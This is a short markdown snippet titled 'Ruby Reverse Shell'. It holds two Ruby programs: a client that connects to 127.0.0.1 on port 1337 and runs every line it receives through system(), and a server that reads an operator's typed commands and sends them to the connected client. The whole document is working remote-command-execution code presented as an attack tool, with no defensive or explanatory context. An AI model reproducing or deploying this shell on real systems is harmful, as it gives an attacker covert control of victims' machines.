## **Ruby Reverse Shell**


### **Client**

```
require "socket"
sock = TCPSocket.new("127.0.0.1" , 1337)

while (1)
system(sock.gets)

end
```

### **Server**

```
require "socket"

sock = TCPServer.new(1337)

loop do
  client = sock.accept()

  puts("client conneted")
  while 1
    print("Command#")
    command = gets.chomp
    client.puts(command)
    puts("#{command}")
end
end
```